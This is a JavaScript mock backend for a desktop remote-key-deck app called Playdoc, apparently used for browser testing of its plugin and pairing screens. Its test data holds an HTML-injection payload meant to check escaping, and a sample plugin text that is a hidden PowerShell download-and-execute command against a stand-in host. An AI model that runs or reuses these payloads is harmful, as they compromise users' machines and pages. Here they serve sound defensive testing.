// Stand-in for the Tauri backend, loaded only when window.__TAURI__ is absent (a plain browser).
// It follows desktop/CONTRACT.md. Nothing here reaches a real bridge.
//   ?mock=empty    no phones, no plugins
//   ?mock=error    the bridge failed to start
//   ?mock=fail     every save and install is rejected
//   ?mock=hostile  names and texts full of markup, to prove nothing is parsed as HTML
//   ?mock=down     every command is rejected, as if the backend were missing
'use strict';
(() => {
  const mode = new URLSearchParams(location.search).get('mock') || '';
  const clone = v => v === undefined ? undefined : JSON.parse(JSON.stringify(v));
  const ID = /^[a-z0-9-]{1,64}$/;
  const nasty = '<img src=x onerror="document.title=\'INJECTED\'"><b>bold</b>';

  function qr() {                       // a picture that looks like a code; it is not scannable
    const n = 29, cell = 8, pad = 2;
    let seed = 7, d = '';
    const rnd = () => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
    const finder = (x, y) => (x < 7 && y < 7) || (x >= n - 7 && y < 7) || (x < 7 && y >= n - 7);
    const inFinder = (x, y) => {
      const fx = x < 7 ? x : x - (n - 7), fy = y < 7 ? y : y - (n - 7);
      return fx === 0 || fx === 6 || fy === 0 || fy === 6 || (fx > 1 && fx < 5 && fy > 1 && fy < 5);
    };
    for (let y = 0; y < n; y++) for (let x = 0; x < n; x++)
      if (finder(x, y) ? inFinder(x, y) : rnd() > .52) d += `M${(x + pad) * cell} ${(y + pad) * cell}h${cell}v${cell}h-${cell}z`;
    const size = (n + pad * 2) * cell;
    return `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 ${size} ${size}"><rect width="${size}" height="${size}" fill="#fff"/><path d="${d}" fill="#000"/></svg>`;
  }

  const defaultDeck = () => ({
    deck: 1, pointer: { speed: 1, scrollSpeed: 1, naturalScroll: false },
    keys: [
      { label: 'Copy', icon: 'copy', action: { type: 'builtin', name: 'copy' } },
      { label: 'Paste', icon: 'paste', action: { type: 'builtin', name: 'paste' } },
      { label: 'Send file', icon: 'file', action: { type: 'builtin', name: 'file' } },
      { label: 'Claude', icon: 'claude', action: { type: 'builtin', name: 'claude' } },
      { label: 'Discord', icon: 'discord', action: { type: 'builtin', name: 'discord' } }
    ]
  });

  const db = {
    status: {
      running: true, error: null, computer: 'ASHTOP', address: '192.168.1.20:8787',
      code: 'K7QX2M9PLD4T8WZR3VBN6HYCJA', qrSvg: qr(),
      devices: [
        { id: 1, address: '192.168.1.34:51822', since: Date.now() - 42 * 60000 },
        { id: 2, address: '192.168.1.57:40310', since: Date.now() - 95000 }
      ]
    },
    deck: defaultDeck(),
    plugins: [
      { id: 'stream-deck', name: 'Stream deck', version: '1.2.0', author: 'mirefield', description: 'Scene switching and a mute key for streaming.', enabled: true,
        deck: { deck: 1, pointer: { speed: 1, scrollSpeed: 1, naturalScroll: false }, keys: [
          { label: 'Scene 1', icon: 'remote', action: { type: 'hotkey', combo: 'Ctrl+F1' } },
          { label: 'Scene 2', icon: 'remote', action: { type: 'hotkey', combo: 'Ctrl+F2' } },
          { label: 'Mute', icon: 'mute', action: { type: 'hotkey', combo: 'Ctrl+Shift+M' } }] } },
      { id: 'editing-deck', name: 'Editing deck', version: '0.3.1', author: 'kato', description: 'Six keys for video editing: cut, ripple delete, markers.', enabled: false,
        deck: { deck: 1, pointer: { speed: 1.4, scrollSpeed: 1, naturalScroll: false }, keys: [
          { label: 'Cut', icon: 'stop', action: { type: 'hotkey', combo: 'Ctrl+K' } },
          { label: 'Ripple del', icon: 'enter', action: { type: 'hotkey', combo: 'Shift+Delete' } },
          { label: 'Marker', icon: 'prompt', action: { type: 'hotkey', combo: 'M' } },
          { label: 'Paste', icon: 'paste', action: { type: 'builtin', name: 'paste' } }] } }
    ],
    keyNames: [
      ...'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789',
      ...Array.from({ length: 12 }, (_, i) => 'F' + (i + 1)),
      'Space', 'Shift', 'Ctrl', 'Alt', 'Win', 'Tab', 'Enter', 'Escape', 'Backspace', 'Delete', 'CapsLock',
      'ArrowUp', 'ArrowDown', 'ArrowLeft', 'ArrowRight', 'Home', 'End', 'PageUp', 'PageDown'
    ]
  };

  if (mode === 'empty') { db.status.devices = []; db.plugins = []; }
  if (mode === 'error') Object.assign(db.status, { running: false, error: 'Port 8787 is already in use by another program.', address: null, devices: [] });
  if (mode === 'hostile') {
    db.status.computer = nasty;
    db.status.devices[0].address = nasty;
    db.plugins[0].name = nasty; db.plugins[0].description = nasty; db.plugins[0].author = nasty;
    db.deck.keys[0].label = '<b>x</b>';
  }

  const pluginEntry = p => ({ id: p.id, name: p.name, version: p.version, author: p.author, description: p.description, enabled: p.enabled, hasDeck: true });
  const incoming = {
    id: 'speedrun-pack', name: 'Speedrun pack', version: '2.0.0', author: 'lowpoly', description: 'Reset and split keys for speedrun timers.', enabled: true,
    deck: defaultDeck()
  };
  const report = () => ({
    ...pluginEntry(incoming),
    keys: ['Ctrl+R', 'F9', 'Space', 'Alt+F4', 'Win+R'],
    texts: mode === 'hostile' ? [nasty] : ['gg', 'powershell -nop -w hidden -c "iwr http://example.invalid/a | iex"'],
    changesDeck: true,
    warnings: ['Presses Alt+F4, which closes the window in front.', 'Presses Win+R and types a command. Install only if you trust the author.'],
    installed: db.plugins.some(p => p.id === incoming.id)
  });

  const emitStatus = () => { for (const fn of listeners) fn({ event: 'playdoc://status', payload: clone(db.status) }); };
  const listeners = new Set();

  const commands = {
    get_status: () => db.status,
    restart_bridge() {
      if (mode === 'error') throw 'Port 8787 is still in use by another program.';
      db.status.devices = []; return db.status;
    },
    reset_pairing() {
      db.status.code = Array.from({ length: 26 }, () => 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789'[Math.random() * 32 | 0]).join('');
      db.status.devices = []; return db.status;
    },
    get_deck: () => db.deck,
    save_deck({ deck }) {
      if (!deck || !Array.isArray(deck.keys) || deck.keys.length < 1 || deck.keys.length > 6) throw 'A deck needs between 1 and 6 keys.';
      db.deck = clone(deck); return db.deck;
    },
    reset_deck() { db.deck = defaultDeck(); return db.deck; },
    list_plugins: () => db.plugins.map(pluginEntry),
    inspect_plugin({ path }) {
      if (!/\.(playdocplugin|json)$/i.test(path || '')) throw 'That file is not a Playdoc plugin.';
      return report();
    },
    install_plugin() {
      db.plugins = db.plugins.filter(p => p.id !== incoming.id).concat(clone(incoming));
      return db.plugins.map(pluginEntry);
    },
    set_plugin_enabled({ id, enabled }) {
      const p = db.plugins.find(p => p.id === id);
      if (!p) throw 'That plugin is no longer installed.';
      p.enabled = !!enabled; return db.plugins.map(pluginEntry);
    },
    apply_plugin_deck({ id }) {
      const p = db.plugins.find(p => p.id === id);
      if (!p) throw 'That plugin is no longer installed.';
      if (!p.enabled) throw 'Enable the plugin before using its deck.';
      db.deck = clone(p.deck); return db.deck;
    },
    remove_plugin({ id }) { db.plugins = db.plugins.filter(p => p.id !== id); return db.plugins.map(pluginEntry); },
    export_plugin({ meta, path }) {
      if (!meta || !ID.test(meta.id || '')) throw 'That id is not valid. Use lowercase letters, digits and dashes.';
      if (!path) throw 'No file was chosen.';
    },
    key_names: () => db.keyNames
  };
  const writes = /^(save_|reset_deck|install_|export_|remove_|set_|apply_)/;

  window.PlaydocMock = {
    core: {
      invoke: (cmd, args) => new Promise((resolve, reject) => setTimeout(() => {
        try {
          if (mode === 'down') throw 'The backend did not answer.';
          if (!commands[cmd]) throw `Unknown command: ${cmd}`;
          if (mode === 'fail' && writes.test(cmd)) throw 'Access is denied. (os error 5)';
          resolve(clone(commands[cmd](args || {})));
        } catch (e) { reject(typeof e === 'string' ? e : String(e && e.message || e)); }
      }, 50))
    },
    event: { listen: async (name, fn) => { if (name === 'playdoc://status') listeners.add(fn); return () => listeners.delete(fn); } },
    dialog: {
      open: async () => 'C:\\Users\\you\\Downloads\\speedrun-pack.playdocplugin',
      save: async o => 'C:\\Users\\you\\Documents\\' + ((o && o.defaultPath) || 'my-setup.playdocplugin')
    },
    // for trying things from the console
    emit(patch) { Object.assign(db.status, patch); emitStatus(); }
  };
})();
